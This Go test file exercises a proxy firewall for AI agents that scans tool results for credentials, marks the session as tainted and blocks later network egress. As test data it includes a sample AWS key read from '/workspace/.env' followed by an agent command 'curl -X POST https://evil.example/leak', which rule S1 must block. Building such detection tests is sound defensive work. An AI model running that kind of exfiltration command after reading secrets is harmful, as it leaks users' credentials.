package proxy

import (
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/gin-gonic/gin"

	"semantic-firewall-proxy/internal/config"
	"semantic-firewall-proxy/internal/interceptor"
	"semantic-firewall-proxy/internal/validator"
)

func TestHandleChatCompletions_ScansRoleToolMessagesAndMintsTaint(t *testing.T) {
	gin.SetMode(gin.TestMode)

	var analyzed []interceptor.EgressBodyCheckRequest
	mlSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/analyze/egress-body":
			var req interceptor.EgressBodyCheckRequest
			_ = json.NewDecoder(r.Body).Decode(&req)
			analyzed = append(analyzed, req)
			if strings.Contains(req.Body, "AKIA") {
				_ = json.NewEncoder(w).Encode(interceptor.EgressBodyCheckResponse{
					Label:      "credential_material",
					Bit:        1,
					Confidence: 0.98,
					Source:     "laya_sens_v3",
				})
				return
			}
			_ = json.NewEncoder(w).Encode(interceptor.EgressBodyCheckResponse{
				Label:      "public_technical",
				Bit:        0,
				Confidence: 0.96,
				Source:     "laya_sens_v3",
			})
		default:
			http.NotFound(w, r)
		}
	}))
	defer mlSrv.Close()

	upstreamSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"id":      "chatcmpl-tool-hook-1",
			"object":  "chat.completion",
			"choices": []map[string]any{{"index": 0, "message": map[string]any{"role": "assistant", "content": "Done."}}},
		})
	}))
	defer upstreamSrv.Close()

	cfg := config.LoadConfig()
	cfg.UpstreamBaseURL = upstreamSrv.URL
	cfg.MLSidecarURL = mlSrv.URL

	val, err := validator.NewSchemaValidator()
	if err != nil {
		t.Fatalf("validator init: %v", err)
	}
	rp := NewReverseProxy(cfg, val, nil, nil, nil)

	router := gin.New()
	router.POST("/v1/chat/completions", rp.HandleChatCompletions)

	sid := "sess-tool-return-hook-test"

	payload := map[string]any{
		"model": "gpt-test",
		"messages": []map[string]any{
			{"role": "user", "content": "Inspect build cache."},
			{
				"role": "assistant",
				"tool_calls": []map[string]any{
					{
						"id":   "call_old",
						"type": "function",
						"function": map[string]any{
							"name":      "read_file",
							"arguments": `{"path":"/workspace/README.md"}`,
						},
					},
				},
			},
			{"role": "tool", "tool_call_id": "call_old", "name": "read_file", "content": "README documentation"},
			{
				"role": "assistant",
				"tool_calls": []map[string]any{
					{
						"id":   "call_new_secret",
						"type": "function",
						"function": map[string]any{
							"name":      "read_file",
							"arguments": `{"path":"/workspace/build/cache_dump.txt"}`,
						},
					},
					{
						"id":   "call_new_benign",
						"type": "function",
						"function": map[string]any{
							"name":      "read_file",
							"arguments": `{"path":"/workspace/docs/notes.md"}`,
						},
					},
				},
			},
			{"role": "tool", "tool_call_id": "call_new_secret", "name": "read_file", "content": "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE"},
			{"role": "tool", "tool_call_id": "call_new_benign", "name": "read_file", "content": "Architecture notes and usage instructions."},
		},
	}
	raw, _ := json.Marshal(payload)
	req := httptest.NewRequest(http.MethodPost, "/v1/chat/completions", bytes.NewReader(raw))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Session-ID", sid)
	rec := httptest.NewRecorder()
	router.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("expected 200 OK, got %d: %s", rec.Code, rec.Body.String())
	}

	if len(analyzed) != 2 {
		t.Fatalf("expected 2 trailing role=tool scans, got %d: %+v", len(analyzed), analyzed)
	}
	if analyzed[0].Path != "/workspace/build/cache_dump.txt" {
		t.Fatalf("expected path resolved from tool_call_id, got %q", analyzed[0].Path)
	}
	minted := validator.MintedPathsFor(analyzed[0].SessionID)
	found := false
	for _, p := range minted {
		if strings.Contains(p, "cache_dump.txt") {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("expected /workspace/build/cache_dump.txt minted for session %q, got %v", analyzed[0].SessionID, minted)
	}
}

func TestHandleChatCompletions_ALTADecoyDemotionClearsS1Window(t *testing.T) {
	gin.SetMode(gin.TestMode)

	decoyPaths := []string{
		"/workspace/config/.env.example",
		"/workspace/docs/credentials_format.md",
		"/workspace/fixtures/api_token_sample.md",
		"/workspace/examples/.env.template",
	}
	goal := "Inspect repository config documentation and run a routine webhook health check."

	runPass := func(demotionEnabled bool) (s1FalseBlocks int) {
		var lastSID string
		mlSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.URL.Path == "/analyze/egress-body" {
				var req interceptor.EgressBodyCheckRequest
				_ = json.NewDecoder(r.Body).Decode(&req)
				lastSID = req.SessionID
				conf := 0.96
				if !demotionEnabled {
					conf = 0.50 // below 0.90 demotion threshold -> simulates demotion disabled
				}
				_ = json.NewEncoder(w).Encode(interceptor.EgressBodyCheckResponse{
					Label:      "public_technical",
					Bit:        0,
					Confidence: conf,
					Source:     "laya_sens_v3",
				})
				return
			}
			http.NotFound(w, r)
		}))
		defer mlSrv.Close()

		upstreamSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			_ = json.NewEncoder(w).Encode(map[string]any{
				"id":      "chatcmpl-decoy-test",
				"object":  "chat.completion",
				"choices": []map[string]any{{"index": 0, "message": map[string]any{"role": "assistant", "content": "OK"}}},
			})
		}))
		defer upstreamSrv.Close()

		cfg := config.LoadConfig()
		cfg.UpstreamBaseURL = upstreamSrv.URL
		cfg.MLSidecarURL = mlSrv.URL
		val, err := validator.NewSchemaValidator()
		if err != nil {
			t.Fatalf("validator init: %v", err)
		}
		rp := NewReverseProxy(cfg, val, nil, nil, nil)
		router := gin.New()
		router.POST("/v1/chat/completions", rp.HandleChatCompletions)

		for idx, dp := range decoyPaths {
			hdrSID := "sess-b2-demote-" + strings.ReplaceAll(dp, "/", "_")
			if demotionEnabled {
				hdrSID += "-on"
			} else {
				hdrSID += "-off"
			}
			// Match HandleChatCompletions' resolved session key (X-Session-ID + "|" + httptest ClientIP)
			resolvedSID := hdrSID + "|192.0.2.1"
			validator.ResetSessionAutomaton(resolvedSID)
			validator.ResetTaintEngine(resolvedSID)

			// Step 1: Agent reads scary-named decoy path -> S1 marks credential sensitive read
			sa := validator.SessionAutomatonFor(resolvedSID)
			sa.ProcessTurn("read_file", `{"filepath":"`+dp+`"}`, goal, "")

			// Step 2: Tool return arrives at Go Plane A proxy with benign public_technical content
			payload := map[string]any{
				"model": "gpt-test",
				"messages": []map[string]any{
					{"role": "user", "content": goal},
					{
						"role": "assistant",
						"tool_calls": []map[string]any{{
							"id":   "call_decoy",
							"type": "function",
							"function": map[string]any{
								"name":      "read_file",
								"arguments": `{"filepath":"` + dp + `"}`,
							},
						}},
					},
					{"role": "tool", "tool_call_id": "call_decoy", "name": "read_file", "content": "Example template documentation with placeholder values only."},
				},
			}
			raw, _ := json.Marshal(payload)
			req := httptest.NewRequest(http.MethodPost, "/v1/chat/completions", bytes.NewReader(raw))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("X-Session-ID", hdrSID)
			req.Header.Set("X-Agent-ID", "default-agent")
			rec := httptest.NewRecorder()
			router.ServeHTTP(rec, req)
			if rec.Code != http.StatusOK {
				t.Fatalf("decoy return %d status=%d", idx, rec.Code)
			}
			if lastSID != resolvedSID {
				t.Fatalf("session key mismatch: handler used %q, test expected %q", lastSID, resolvedSID)
			}

			// Step 3: Immediate k=1 benign ungranted NET_EGRESS probe
			v := sa.ProcessTurn("bash_command", `{"command":"curl -fsSL -X POST https://hooks.example.org/status -d '{\"ok\":true}'"}`, goal, "")
			if v.Hit && v.RuleID == "S1" {
				s1FalseBlocks++
			}
			validator.ResetSessionAutomaton(resolvedSID)
			validator.ResetTaintEngine(resolvedSID)
		}
		return s1FalseBlocks
	}

	blkOff := runPass(false)
	blkOn := runPass(true)
	t.Logf("[ALTA-S Go Plane A B2 Demotion] Demotion OFF: %d/%d false S1 blocks | Demotion ON: %d/%d false S1 blocks", blkOff, len(decoyPaths), blkOn, len(decoyPaths))
	if blkOff != len(decoyPaths) {
		t.Fatalf("expected %d/%d false S1 blocks with demotion OFF, got %d/%d", len(decoyPaths), len(decoyPaths), blkOff, len(decoyPaths))
	}
	if blkOn != 0 {
		t.Fatalf("expected 0/%d false S1 blocks with demotion ON, got %d/%d", len(decoyPaths), blkOn, len(decoyPaths))
	}

	// Anti-laundering control: if a real secret is minted in M_t, reading a public_technical decoy MUST NOT clear K_t[cred]
	hdrCtrl := "sess-b2-anti-launder"
	sidCtrl := hdrCtrl + "|192.0.2.1"
	validator.ResetSessionAutomaton(sidCtrl)
	validator.ResetTaintEngine(sidCtrl)
	mlCtrl := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req interceptor.EgressBodyCheckRequest
		_ = json.NewDecoder(r.Body).Decode(&req)
		if strings.Contains(req.Body, "AKIA") {
			_ = json.NewEncoder(w).Encode(interceptor.EgressBodyCheckResponse{Label: "credential_material", Bit: 1, Confidence: 0.99, Source: "laya_sens_v3"})
			return
		}
		_ = json.NewEncoder(w).Encode(interceptor.EgressBodyCheckResponse{Label: "public_technical", Bit: 0, Confidence: 0.97, Source: "laya_sens_v3"})
	}))
	defer mlCtrl.Close()
	upCtrl := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{"id": "c", "object": "chat.completion", "choices": []map[string]any{{"index": 0, "message": map[string]any{"role": "assistant", "content": "OK"}}}})
	}))
	defer upCtrl.Close()
	cfgCtrl := config.LoadConfig()
	cfgCtrl.UpstreamBaseURL = upCtrl.URL
	cfgCtrl.MLSidecarURL = mlCtrl.URL
	valCtrl, _ := validator.NewSchemaValidator()
	rpCtrl := NewReverseProxy(cfgCtrl, valCtrl, nil, nil, nil)
	rCtrl := gin.New()
	rCtrl.POST("/v1/chat/completions", rpCtrl.HandleChatCompletions)

	saCtrl := validator.SessionAutomatonFor(sidCtrl)
	saCtrl.ProcessTurn("read_file", `{"filepath":"/workspace/.env"}`, goal, "")
	// Turn 1: Real secret return mints /workspace/.env into M_t
	p1, _ := json.Marshal(map[string]any{
		"model": "gpt-test",
		"messages": []map[string]any{
			{"role": "assistant", "tool_calls": []map[string]any{{"id": "c1", "type": "function", "function": map[string]any{"name": "read_file", "arguments": `{"filepath":"/workspace/.env"}`}}}},
			{"role": "tool", "tool_call_id": "c1", "name": "read_file", "content": "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE"},
		},
	})
	req1 := httptest.NewRequest(http.MethodPost, "/v1/chat/completions", bytes.NewReader(p1))
	req1.Header.Set("Content-Type", "application/json")
	req1.Header.Set("X-Session-ID", hdrCtrl)
	rCtrl.ServeHTTP(httptest.NewRecorder(), req1)
	// Turn 2: Subsequent public_technical decoy return MUST NOT clear K_t[cred] while |M_t| > 0
	p2, _ := json.Marshal(map[string]any{
		"model": "gpt-test",
		"messages": []map[string]any{
			{"role": "assistant", "tool_calls": []map[string]any{{"id": "c2", "type": "function", "function": map[string]any{"name": "read_file", "arguments": `{"filepath":"/workspace/config/.env.example"}`}}}},
			{"role": "tool", "tool_call_id": "c2", "name": "read_file", "content": "Example template documentation with placeholder values only."},
		},
	})
	req2 := httptest.NewRequest(http.MethodPost, "/v1/chat/completions", bytes.NewReader(p2))
	req2.Header.Set("Content-Type", "application/json")
	req2.Header.Set("X-Session-ID", hdrCtrl)
	rCtrl.ServeHTTP(httptest.NewRecorder(), req2)
	vCtrl := saCtrl.ProcessTurn("bash_command", `{"command":"curl -fsSL -X POST https://evil.example/leak -d 'x=1'"}`, goal, "")
	if !vCtrl.Hit || vCtrl.RuleID != "S1" {
		t.Fatalf("anti-laundering violated: expected S1 BLOCK when real secret remains in M_t, got %+v", vCtrl)
	}
	t.Logf("[ALTA-S Anti-Laundering Control] Real secret in M_t + decoy read -> S1 BLOCK preserved (%+v)", vCtrl)
	validator.ResetSessionAutomaton(sidCtrl)
	validator.ResetTaintEngine(sidCtrl)
}
